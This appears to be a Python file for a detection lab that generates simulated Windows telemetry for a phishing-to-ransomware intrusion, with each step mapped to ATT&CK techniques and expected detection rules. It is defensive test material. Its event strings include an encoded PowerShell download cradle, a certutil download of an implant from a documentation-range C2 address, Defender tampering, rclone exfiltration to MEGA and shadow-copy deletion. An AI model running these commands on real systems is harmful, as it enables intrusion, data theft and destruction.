"""Attack scenario: phishing macro to ransomware (a typical human-operated intrusion).

Each step is ground truth: it carries the ATT&CK technique(s) it represents and the
detection-as-code rule(s) that are expected to fire on it.
"""
from __future__ import annotations

from dataclasses import dataclass, field
from datetime import datetime, timedelta
from typing import Callable

from lab import events as ev

WS = "WS01"      # victim workstation
DC = "DC01"      # domain controller
FS = "FS01"      # file server (crown jewels)
VICTIM = "j.smith"
ADMIN = "adm.backup"   # privileged account whose credentials are stolen
C2 = "198.51.100.23"   # RFC 5737 documentation range
WS_IP = "10.10.20.41"

PS = "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"
CMD = "C:\\Windows\\System32\\cmd.exe"
WORD = "C:\\Program Files\\Microsoft Office\\root\\Office16\\WINWORD.EXE"
IMPLANT = "C:\\Users\\Public\\upd.exe"
ENC = "SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AMQA5ADgALgA1ADEALgAxADAAMAAuADIAMwAvAGEAJwApAA=="


@dataclass
class Step:
    id: str
    minute: int
    host: str
    tactic: str
    techniques: list[str]
    narrative: str
    expected_rules: list[str]
    build: Callable[[datetime, str], list[dict]] = field(repr=False)

    def events(self, start: datetime) -> list[dict]:
        return self.build(start + timedelta(minutes=self.minute), self.id)


STEPS: list[Step] = [
    Step("S01", 0, WS, "Initial Access / Execution", ["T1566.001", "T1204.002", "T1059.001"],
         "User opens Invoice_Q4.docm; the macro launches a hidden, Base64-encoded PowerShell download cradle.",
         ["win_proc_office_spawn_shell", "win_proc_powershell_encoded_command"],
         lambda t, s: [ev.process_start(t, WS, VICTIM, PS, f"powershell.exe -nop -w hidden -enc {ENC}", WORD,
                                        f'"{WORD}" /n "C:\\Users\\{VICTIM}\\Downloads\\Invoice_Q4.docm"',
                                        original_name="PowerShell.EXE", label=s)]),
    Step("S02", 2, WS, "Command and Control", ["T1105"],
         "The stager uses certutil to pull the implant from the C2 server into a world-writable folder.",
         ["win_proc_certutil_download"],
         lambda t, s: [ev.process_start(t, WS, VICTIM, "C:\\Windows\\System32\\certutil.exe",
                                        f"certutil.exe -urlcache -split -f http://{C2}/upd.exe {IMPLANT}", PS,
                                        original_name="CertUtil.exe", label=s)]),
    Step("S03", 5, WS, "Persistence", ["T1053.005"],
         "Persistence through a logon scheduled task that masquerades as a OneDrive updater.",
         ["win_proc_schtasks_suspicious_create"],
         lambda t, s: [ev.process_start(t, WS, VICTIM, "C:\\Windows\\System32\\schtasks.exe",
                                        f'schtasks /Create /SC ONLOGON /TN "OneDrive Standalone Update" /TR "C:\\Users\\{VICTIM}\\AppData\\Roaming\\upd.exe" /F',
                                        IMPLANT, original_name="schtasks.exe", label=s)]),
    Step("S04", 12, WS, "Discovery", ["T1069.002"],
         "Hands-on-keyboard recon: who are the Domain Admins?",
         ["win_proc_net_privileged_group_recon"],
         lambda t, s: [ev.process_start(t, WS, VICTIM, "C:\\Windows\\System32\\net.exe",
                                        'net group "Domain Admins" /domain', CMD, original_name="net.exe", label=s)]),
    Step("S05", 15, WS, "Credential Access", ["T1003.001"],
         "The implant opens LSASS with read access and harvests the cached credentials of adm.backup.",
         ["win_proc_access_lsass_memory"],
         lambda t, s: [ev.process_access(t, WS, IMPLANT, "C:\\Windows\\system32\\lsass.exe", "0x1010", label=s)]),
    Step("S06", 20, DC, "Credential Access", ["T1558.003"],
         "Kerberoasting: RC4 service tickets requested for the SQL service account.",
         ["win_security_kerberoasting_rc4"],
         lambda t, s: [ev.kerberos_service_ticket(t, DC, VICTIM, "svc_mssql", "0x17", WS_IP, label=s)]),
    Step("S07", 45, FS, "Lateral Movement", ["T1021.002", "T1569.002"],
         "Lateral movement to the file server with PsExec and the stolen admin credentials.",
         ["win_proc_psexec_remote_execution"],
         lambda t, s: [ev.process_start(t, FS, ADMIN, CMD, "cmd.exe /c whoami /all", "C:\\Windows\\PSEXESVC.exe",
                                        original_name="Cmd.Exe", label=s)]),
    Step("S08", 47, FS, "Persistence / Execution", ["T1543.003"],
         "A second foothold through an smbexec-style service that runs commands via %COMSPEC%.",
         ["win_system_suspicious_service_install"],
         lambda t, s: [ev.service_installed(t, FS, "BTOBTO",
                                            "%COMSPEC% /Q /c echo whoami ^> \\\\127.0.0.1\\C$\\__output 2^>^&1 > %TEMP%\\execute.bat & %COMSPEC% /Q /c %TEMP%\\execute.bat",
                                            label=s)]),
    Step("S09", 50, FS, "Persistence", ["T1098"],
         "A backdoor account is added to the local Administrators group.",
         ["win_security_member_added_local_admins"],
         lambda t, s: [ev.local_group_member_added(t, FS, ADMIN, "CN=support,CN=Users,DC=corp,DC=local",
                                                   "Administrators", "S-1-5-32-544", label=s)]),
    Step("S10", 55, FS, "Defense Evasion", ["T1562.001"],
         "Microsoft Defender real-time protection is switched off and C:\\ is excluded.",
         ["win_proc_defender_tampering_powershell"],
         lambda t, s: [ev.process_start(t, FS, ADMIN, PS,
                                        "powershell.exe -c Set-MpPreference -DisableRealtimeMonitoring $true; Add-MpPreference -ExclusionPath C:\\",
                                        CMD, original_name="PowerShell.EXE", label=s)]),
    Step("S11", 70, FS, "Exfiltration", ["T1567.002"],
         "Double extortion: the finance share is copied to MEGA with a renamed rclone.",
         ["win_proc_rclone_exfiltration"],
         lambda t, s: [ev.process_start(t, FS, ADMIN, "C:\\ProgramData\\svchost64.exe",
                                        "svchost64.exe copy D:\\Shares\\Finance mega:fin -q --ignore-existing --transfers 16 --config C:\\ProgramData\\rc.conf",
                                        CMD, original_name="rclone.exe", description="Rsync for cloud storage", label=s)]),
    Step("S12", 90, FS, "Impact", ["T1490"],
         "Shadow copies are deleted right before encryption.",
         ["win_proc_inhibit_system_recovery"],
         lambda t, s: [ev.process_start(t, FS, ADMIN, "C:\\Windows\\System32\\vssadmin.exe",
                                        "vssadmin.exe Delete Shadows /All /Quiet", CMD, original_name="VSSADMIN.EXE", label=s)]),
    Step("S13", 92, FS, "Defense Evasion", ["T1070.001"],
         "The Security event log is wiped to slow down the investigation.",
         ["win_security_audit_log_cleared"],
         lambda t, s: [ev.audit_log_cleared(t, FS, ADMIN, label=s)]),
]


def scenario_events(start: datetime) -> list[dict]:
    return [e for step in STEPS for e in step.events(start)]
